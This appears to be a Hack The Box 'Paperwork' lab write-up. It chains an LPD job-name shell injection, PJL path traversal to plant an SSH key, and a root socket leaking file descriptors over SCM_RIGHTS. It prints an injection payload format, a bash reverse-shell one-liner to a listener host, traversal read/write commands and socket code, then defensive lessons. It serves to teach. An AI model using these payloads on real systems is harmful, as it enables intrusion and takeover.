# Paperwork: Technical Writeup (Public Copy)

**Target:** HTB Paperwork, Linux (OpenSSH 10.0p2 Ubuntu, Apache, custom LPD on 1515) · **Authorized lab exercise only**
**Chain:** source disclosure on the intake portal, command injection in the LPD job name, a JetDirect/PJL path traversal used to write an SSH key, and a root-owned management socket that hands a privileged file descriptor to an unprivileged client over `SCM_RIGHTS`.

> Public writeups supplied the route. Every step below was re-executed against the assigned lab host. Credentials and flags are redacted.

## 1. Reconnaissance

Three ports matter externally: 22 (OpenSSH 10.0p2), 80 (Apache) and **1515**, which reports as `ifor-protocol` but answers the LPD handshake. Port 9100 is closed from outside; it is a JetDirect service bound to loopback.

The IP answers with a 301 to `paperwork.htb`. The site is an "Intake Portal" for a document archiving service, and it is unusually helpful: it states the protocol (`RFC 1179`), names the target queue (`archive_intake`) and links the processor source at `/download/archive`.

That download is a zip containing `server.py`, the LPD daemon on 1515.

## 2. The bug in the source

The handler accepts command byte `2` (receive job) and validates the queue, then reads a control file whose announced size it trusts:

```python
parts = chunk[1:].decode(errors="ignore").split()
size = int(parts[0])
...
for line in decoded_content.split('\n'):
    if line.startswith('J'):
        job_name = line[1:]
subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```

`job_name` comes straight from the control file and is interpolated into a shell command. A single quote in the `J` line ends the echo and everything after it is a new command. The daemon runs as `lp`.

Two protocol details make the difference between a working exploit and a silent failure:

1. **Send the header alone.** The server reads the header with one `recv(1024)` and then reads exactly the announced number of bytes for the body. If the header and control file arrive in the same segment, the body is consumed as part of that first read and the payload never runs, with no error to show for it.
2. **Quote for the echo.** The injected line has to close the existing quote, run the command, and reopen a quote so the trailing `'` of the wrapper still parses: `Jx'; <command>; '#`.

A reverse shell follows within one connection:

```bash
python3 lpd_rce.py <target> 1515 archive_intake \
  "bash -c 'bash -i >& /dev/tcp/<lhost>/4444 0>&1'"
```

The shell lands in `/opt/LPDServer` as `lp`.

## 3. JetDirect on loopback

From `lp`, `ss -tlnp` shows what the outside could not see: the LPD service on 1515, a JetDirect listener on `127.0.0.1:9100`, DNS stubs, and a second loopback listener on 1337.

`/run/paperwork/mgmt.sock` is `root:archivist` with mode `0660`, so `lp` cannot open it. The JetDirect service is the way to become `archivist`, because it runs as that account and speaks PJL.

PJL gives file read and write relative to the printer's spool root, and the traversal depth is instance specific. On this host `../` and `../../` both return `FILEERROR=1`, while three levels works:

```bash
# read
@PJL FSUPLOAD NAME="../../../etc/passwd" OFFSET=0 SIZE=999999

# write: NAME must precede SIZE or the server rejects the command
@PJL FSDOWNLOAD NAME="../../../home/archivist/.ssh/authorized_keys" SIZE=<len>
```

`archivist` already had an `authorized_keys`, empty, so a single write of a public key is enough. SSH with the matching private key gives `user.txt`. There is no sudo on this host, so the escalation is not a sudo rule.

## 4. Root: a file descriptor over a socket

`/run/paperwork/mgmt.sock` is a management socket owned by root but group readable by `archivist`. Connecting and doing nothing returns nothing. It responds to an event: a PJL command that trips a security policy, such as reading a file outside the spool.

```python
# trip the violation on 9100
s = socket.create_connection(("127.0.0.1", 9100))
s.sendall(b'@PJL FSUPLOAD NAME="../../../root/root.txt" OFFSET=0 SIZE=999999\n')

# then collect what the daemon sends
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/paperwork/mgmt.sock")
msg, ancdata, _, _ = s.recvmsg(4096, socket.CMSG_SPACE(4))
```

The reply is `ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED.` with **two descriptors attached** through `SCM_RIGHTS`: fd 4 is the printer service log, and fd 5 is a small file of configuration containing `ADMIN_PASSWORD=`.

This is the flaw worth naming. A root process decided that the appropriate forensic response to an unprivileged event was to hand that event's client an open, privileged file descriptor. `SCM_RIGHTS` passes the descriptor, not a copy of the file, so the receiver reads with the sender's privilege and with no path check at all.

The password is reused for the root account, and root SSH login is enabled with it, so `su` or plain SSH ends the box at `root.txt`.

## 5. Defensive takeaways

- Never interpolate protocol fields into a shell. The LPD job name, queue and host fields are attacker controlled by definition.
- Legacy print protocols have no authentication. An LPD gateway on a public interface is remote code execution waiting for one bad string operation.
- PJL gives filesystem access relative to the spool. It should not run as an account with a home directory full of trust material, and it should not accept traversal at all.
- Do not pass file descriptors across a privilege boundary, especially in response to an event an unprivileged client can trigger. If a privileged process must share state, send data with an explicit allowlist and an audited path.
- Administrator passwords must not be reused for interactive accounts, and root SSH login should be disabled.
- Publishing the processor source made this box easier, but the vulnerability was in the design, not the disclosure.

## Evidence handling

Flags were stored only in the local workspace and submitted through the authorized lab interface. No credential or flag value appears in this document.